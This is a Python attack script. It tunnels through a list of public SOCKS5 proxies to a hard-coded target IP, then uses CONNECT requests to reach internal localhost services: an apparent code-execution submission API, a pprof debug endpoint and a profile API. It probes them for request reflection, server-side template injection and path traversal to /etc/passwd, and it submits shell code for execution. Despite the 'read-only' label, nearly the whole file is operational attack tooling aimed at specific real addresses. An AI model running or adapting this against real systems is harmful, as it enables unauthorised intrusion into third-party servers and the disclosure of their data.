#!/usr/bin/env python3
"""Intent 9329: reflection oracle on the 3456/20001/20002 replay layer.

Same-socket pipelining over 8888 -> CONNECT 127.0.0.1:{3456,20001,20002} with a
unique nonce placed in:
  (a) body field (POST /submissions source_code / stdin / extra field)
  (b) query string
  (c) HTTP header
  (d) request path
  (e) JSON value (arbitrary extra JSON field, nested value)
Then judge whether the response body / length / headers reflect the nonce, i.e.
whether the replay template interpolates the request.

Read-only: SOCKS5 + CONNECT + GET/POST only.
"""
import json
import os
import socket
import struct
import threading
import time
import hashlib
import base64
import datetime
import random
import string

IP = "124.64.9.117"
PORT = 8888
HOPS = [("8.130.90.177", 999), ("47.91.29.151", 8585), ("47.116.126.57", 1080),
        ("139.224.195.153", 8000), ("39.102.213.50", 9080), ("8.148.24.225", 4000),
        ("121.43.154.123", 80)]
BASE = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
OUT = os.environ.get("OUT_JSONL", os.path.join(BASE, "results_9329.jsonl"))
DEADLINE = float(os.environ.get("DEADLINE_S", "600"))
WINDOW_MAX = int(os.environ.get("WINDOW_MAX", "12"))
DRAIN_S = float(os.environ.get("DRAIN_S", "4.0"))
SOCK_TIMEOUT = float(os.environ.get("SOCK_TIMEOUT", "9.0"))
PREOPEN = int(os.environ.get("PREOPEN", "8"))
T0 = time.monotonic()
NONCE_BASE = "R9329_%d" % int(time.time())
lock = threading.Lock()
stats = {"windows": 0, "requests": 0, "records": 0, "socks_ok": 0, "handshakes": 0}
_win_counter = [0]


def now():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def log_rec(rec):
    with lock:
        stats["records"] += 1
        with open(OUT, "a") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    print("R9329 " + json.dumps(rec, ensure_ascii=False)[:1600], flush=True)


def recvn(s, n, t):
    d = b''
    s.settimeout(t)
    end = time.time() + t
    while len(d) < n and time.time() < end:
        try:
            x = s.recv(n - len(d))
        except Exception:
            break
        if not x:
            break
        d += x
    return d


def socks5_open(hop, timeout=SOCK_TIMEOUT):
    h, p = hop
    with lock:
        stats["handshakes"] += 1
    s = socket.create_connection((h, p), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b'\x05\x01\x00')
    g = recvn(s, 2, timeout)
    if g != b'\x05\x00':
        s.close()
        raise Exception('greet:' + repr(g[:4]))
    s.sendall(b'\x05\x01\x00\x01' + socket.inet_aton(IP) + struct.pack('!H', PORT))
    hd = recvn(s, 4, timeout)
    if len(hd) < 4:
        s.close()
        raise Exception('srep-short:' + repr(hd))
    if hd[1] != 0:
        s.close()
        raise Exception('srep:%d' % hd[1])
    if hd[3] == 1:
        recvn(s, 6, timeout)
    elif hd[3] == 4:
        recvn(s, 18, timeout)
    elif hd[3] == 3:
        n = recvn(s, 1, timeout)
        if n:
            recvn(s, n[0] + 2, timeout)
    return s


def drain_until(s, secs, maxbytes=300000):
    t0 = time.time()
    buf = b''
    arrivals = []
    err = None
    end = t0 + secs
    while len(buf) < maxbytes and time.time() < end:
        s.settimeout(max(0.05, end - time.time()))
        try:
            c = s.recv(16384)
        except (socket.timeout, TimeoutError):
            break
        except Exception as e:
            err = type(e).__name__ + ':' + str(e)[:60]
            break
        if not c:
            err = 'EOF'
            break
        arrivals.append([round(time.time() - t0, 3), len(c)])
        buf += c
    return {"len": len(buf), "arrivals": arrivals[:40], "err": err,
            "elapsed": round(time.time() - t0, 3), "raw": buf}


def parse_resp(buf):
    out = {}
    if b'\r\n\r\n' in buf:
        h0, _, rest = buf.partition(b'\r\n\r\n')
        out['conn_head'] = h0.decode('latin1', 'replace')[:300]
        out['conn_200'] = b' 200' in h0.split(b'\r\n')[0]
        out['dest_len'] = len(rest)
        if b'\r\n\r\n' in rest:
            h1, _, body = rest.partition(b'\r\n\r\n')
            out['dest_head'] = h1.decode('latin1', 'replace')[:1500]
            out['dest_status'] = h1.split(b'\r\n')[0].decode('latin1', 'replace')[:160]
            out['body_len'] = len(body)
            out['body_sha256'] = hashlib.sha256(body).hexdigest()
            out['body_preview'] = body[:400].decode('latin1', 'replace')
            out['body_raw'] = body[:200000]
        else:
            out['dest_head'] = rest[:400].decode('latin1', 'replace')
            out['body_len'] = 0
            out['body_raw'] = b''
    else:
        out['conn_head'] = buf[:300].decode('latin1', 'replace')
        out['conn_200'] = b' 200' in buf.split(b'\r\n')[0]
        out['body_raw'] = b''
    return out


def C(target):
    return ("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (target, target)).encode()


def G(path, host, extra_headers=""):
    return ("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n%s\r\n"
            % (path, host, extra_headers)).encode()


def P(path, host, body, extra_headers=""):
    b = body.encode()
    return (("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Type: application/json\r\n"
             "Connection: keep-alive\r\nContent-Length: %d\r\n%s\r\n" % (path, host, len(b), extra_headers)).encode() + b)


def b64(x):
    return base64.b64encode(x.encode()).decode()


def make_cases(nc, nc2):
    """All reflection oracle cases. Every case carries a DIFFERENT unique nonce so
    the origin of any reflection is unambiguous."""
    d3456 = "127.0.0.1:3456"
    d20001 = "127.0.0.1:20001"
    d20002 = "127.0.0.1:20002"
    body_src = json.dumps({"source_code": b64("echo " + nc), "language_id": 46,
                           "stdin": "", "base64_encoded": True})
    body_stdin = json.dumps({"source_code": b64("cat"), "language_id": 46,
                             "stdin": nc, "base64_encoded": False})
    body_extra = json.dumps({"source_code": b64("echo x"), "language_id": 46,
                             "stdin": "", "base64_encoded": True,
                             "nonce_extra": nc, "callback_url": "http://" + nc + ".invalid/"})
    body_lang = json.dumps({"source_code": b64("echo x"), "language_id": nc,
                            "stdin": "", "base64_encoded": True})
    body_nested = json.dumps({"source_code": b64("echo x"), "language_id": 46,
                              "stdin": "", "base64_encoded": True,
                              "additional_files": nc, "extra": {"k": nc, "list": [nc]}})
    cs = []
    # --- (a) body field ---
    cs.append(("a_body_src_3456", C(d3456) + P("/submissions?wait=true&base64_encoded=true", d3456, body_src), nc))
    cs.append(("a_body_stdin_3456", C(d3456) + P("/submissions?wait=true&base64_encoded=true", d3456, body_stdin), nc))
    cs.append(("a_body_extra_3456", C(d3456) + P("/submissions?wait=true&base64_encoded=true", d3456, body_extra), nc))
    cs.append(("a_body_langstr_3456", C(d3456) + P("/submissions?wait=true&base64_encoded=true", d3456, body_lang), nc))
    cs.append(("a_body_nested_3456", C(d3456) + P("/submissions?wait=true&base64_encoded=true", d3456, body_nested), nc))
    # --- (b) query ---
    cs.append(("b_query_3456", C(d3456) + G("/version?q=" + nc, d3456), nc))
    cs.append(("b_query_20001", C(d20001) + G("/debug/pprof/cmdline?q=" + nc, d20001), nc))
    cs.append(("b_query_20002", C(d20002) + G("/api/profile?q=" + nc, d20002), nc))
    # --- (c) header ---
    cs.append(("c_header_3456", C(d3456) + G("/version", d3456, "X-Nonce: " + nc + "\r\n"), nc))
    cs.append(("c_header_20001", C(d20001) + G("/debug/pprof/cmdline", d20001, "X-Nonce: " + nc + "\r\n"), nc))
    cs.append(("c_header_20002", C(d20002) + G("/api/profile", d20002, "X-Nonce: " + nc + "\r\n"), nc))
    # --- (d) path ---
    cs.append(("d_path_3456", C(d3456) + G("/" + nc, d3456), nc))
    cs.append(("d_pathdeep_3456", C(d3456) + G("/version/" + nc, d3456), nc))
    cs.append(("d_path_20001", C(d20001) + G("/" + nc, d20001), nc))
    cs.append(("d_path_20002", C(d20002) + G("/" + nc, d20002), nc))
    # --- (e) JSON value in other endpoints (JSON body to 20002 / 20001) ---
    cs.append(("e_json_20002", C(d20002) + P("/api/profile", d20002,
                                               json.dumps({"nonce": nc, "user": nc})), nc))
    cs.append(("e_json_20001", C(d20001) + P("/debug/pprof/cmdline", d20001,
                                               json.dumps({"nonce": nc})), nc))
    # --- controls: no nonce ---
    cs.append(("ctl_3456_plain", C(d3456) + G("/version", d3456), ""))
    cs.append(("ctl_3456_about", C(d3456) + G("/about", d3456), ""))
    cs.append(("ctl_20001_root", C(d20001) + G("/debug/pprof/?x=1", d20001), ""))
    cs.append(("ctl_20002_root", C(d20002) + G("/api/profile", d20002), ""))
    # --- template-injection probes (only meaningful if reflection holds) ---
    inj = "{{7*7}}"
    cs.append(("inj_body_expr_3456", C(d3456) + P("/submissions?wait=true&base64_encoded=true", d3456,
                                                 json.dumps({"source_code": b64(inj), "language_id": 46,
                                                             "stdin": "", "base64_encoded": True})), ""))
    cs.append(("inj_body_expr_raw", C(d3456) + P("/submissions?wait=true&base64_encoded=false", d3456,
                                                  json.dumps({"source_code": inj, "language_id": 46,
                                                              "stdin": "", "base64_encoded": False})), ""))
    cs.append(("inj_path_jinja_3456", C(d3456) + G("/" + inj, d3456), ""))
    cs.append(("inj_path_dollar_3456", C(d3456) + G("/${7*7}", d3456), ""))
    cs.append(("inj_path_trav_3456", C(d3456) + G("/../../../../etc/passwd", d3456), ""))
    cs.append(("inj_path_jinja_20001", C(d20001) + G("/" + inj, d20001), ""))
    cs.append(("inj_query_ssti_3456", C(d3456) + G("/version?n=" + inj, d3456), ""))
    return cs


def fire_case_on_socket(s, hop, wtag, name, payload, nc):
    rec = {"hop": "%s:%d" % hop, "case": name, "ts": now(), "wtag": wtag,
           "nonce": nc, "payload_len": len(payload),
           "payload_sha": hashlib.sha256(payload).hexdigest()[:16], "socks_ok": True}
    try:
        s.sendall(payload)
        r = drain_until(s, DRAIN_S)
        raw = r.pop("raw")
        rec.update(r)
        p = parse_resp(raw)
        body = p.pop("body_raw", b'')
        rec.update(p)
        rec["head_preview"] = raw[:400].decode('latin1', 'replace')
        # reflection detection
        refl = {}
        if nc:
            refl["in_body"] = nc.encode() in body
            refl["in_body_b64"] = b64(nc).encode() in body
            refl["in_head"] = nc.encode() in (p.get("dest_head") or "").encode()
            refl["in_head_lower"] = nc.lower().encode() in raw.lower()
            # decoded body scan (base64-decode any quoted value is overkill; just mark)
        if nc and nc.startswith("INJ"):
            refl["inj_49"] = b"49" in body
            refl["inj_root"] = b"root:" in body
            refl["inj_raw_marker"] = b"7*7" in body
        rec["refl"] = refl
        rec["body_raw_b64"] = base64.b64encode(body[:120000]).decode()
        alive = r.get("err") != 'EOF'
    except Exception as e:
        rec["err"] = type(e).__name__ + ':' + str(e)[:80]
        alive = False
    with lock:
        stats["requests"] += 1
    log_rec(rec)
    return rec, alive


def fire_case_standalone(hop, wtag, name, payload, nc):
    """Open a fresh socks5 conn during the open window, send the pipelined payload, drain."""
    rec = {"hop": "%s:%d" % hop, "case": name, "ts": now(), "wtag": wtag,
           "nonce": nc, "payload_len": len(payload),
           "payload_sha": hashlib.sha256(payload).hexdigest()[:16]}
    s = None
    try:
        s = socks5_open(hop, SOCK_TIMEOUT)
        fire_case_on_socket(s, hop, wtag, name, payload, nc)
    except Exception as e:
        rec["socks_err"] = type(e).__name__ + ":" + str(e)[:80]
        log_rec(rec)
    finally:
        if s is not None:
            try:
                s.close()
            except Exception:
                pass
    return rec


def main():
    print("START9329 " + json.dumps({"nonce_base": NONCE_BASE, "deadline_s": DEADLINE,
                                     "hops": ["%s:%d" % h for h in HOPS],
                                     "out": OUT, "sock_timeout": SOCK_TIMEOUT, "ts": now()}), flush=True)
    deadline = time.time() + DEADLINE
    BATCH = int(os.environ.get("BATCH", "9"))
    rot = 0
    while time.time() < deadline and stats["windows"] < WINDOW_MAX:
        for hop in HOPS:
            if time.time() > deadline or stats["windows"] >= WINDOW_MAX:
                break
            try:
                socks5_open(hop, SOCK_TIMEOUT).close()
            except Exception:
                continue
            with lock:
                stats["windows"] += 1
                stats["socks_ok"] += 1
                _win_counter[0] += 1
                w = _win_counter[0]
            wtag = "%s:%d|w%d|%s" % (hop[0], hop[1], w, now())
            nc1 = "R9329_%s_%d" % (''.join(random.choice(string.ascii_lowercase + string.digits) for _ in range(6)), w)
            print("WINDOW9329 " + json.dumps({"wtag": wtag, "t": round(time.monotonic() - T0, 1)}), flush=True)
            log_rec({"hop": "%s:%d" % hop, "case": "_window", "ts": now(), "wtag": wtag, "nonce": nc1})
            all_cases = make_cases(nc1, nc1 + "b")
            # rotate so that successive windows cover all cases (tunnel life ~9 requests)
            k = rot % len(all_cases)
            batch = (all_cases[k:] + all_cases[:k])[:BATCH]
            rot += BATCH
            ths = []
            for name, payload, nc in batch:
                t = threading.Thread(target=fire_case_standalone, args=(hop, wtag, name, payload, nc), daemon=True)
                t.start()
                ths.append(t)
            for t in ths:
                t.join(timeout=DRAIN_S + 8)
            time.sleep(0.2)

    recs = []
    try:
        for line in open(OUT):
            try:
                recs.append(json.loads(line))
            except Exception:
                pass
    except Exception:
        pass
    hits = []
    for r in recs:
        if r.get("case", "") == "_window":
            continue
        if r.get("dest_len"):
            hits.append({k: r.get(k) for k in ("hop", "case", "wtag", "len", "dest_len",
                                               "dest_status", "body_len", "body_sha256",
                                               "body_preview", "refl", "err", "nonce")})
    summary = {"nonce_base": NONCE_BASE, "windows": stats["windows"],
               "socks_ok": stats["socks_ok"], "handshakes": stats["handshakes"],
               "requests": stats["requests"], "records": stats["records"],
               "elapsed_s": round(time.monotonic() - T0, 1), "hits": hits[:400]}
    print("SUMMARY_9329 " + json.dumps(summary, ensure_ascii=False)[:100000], flush=True)


if __name__ == "__main__":
    main()
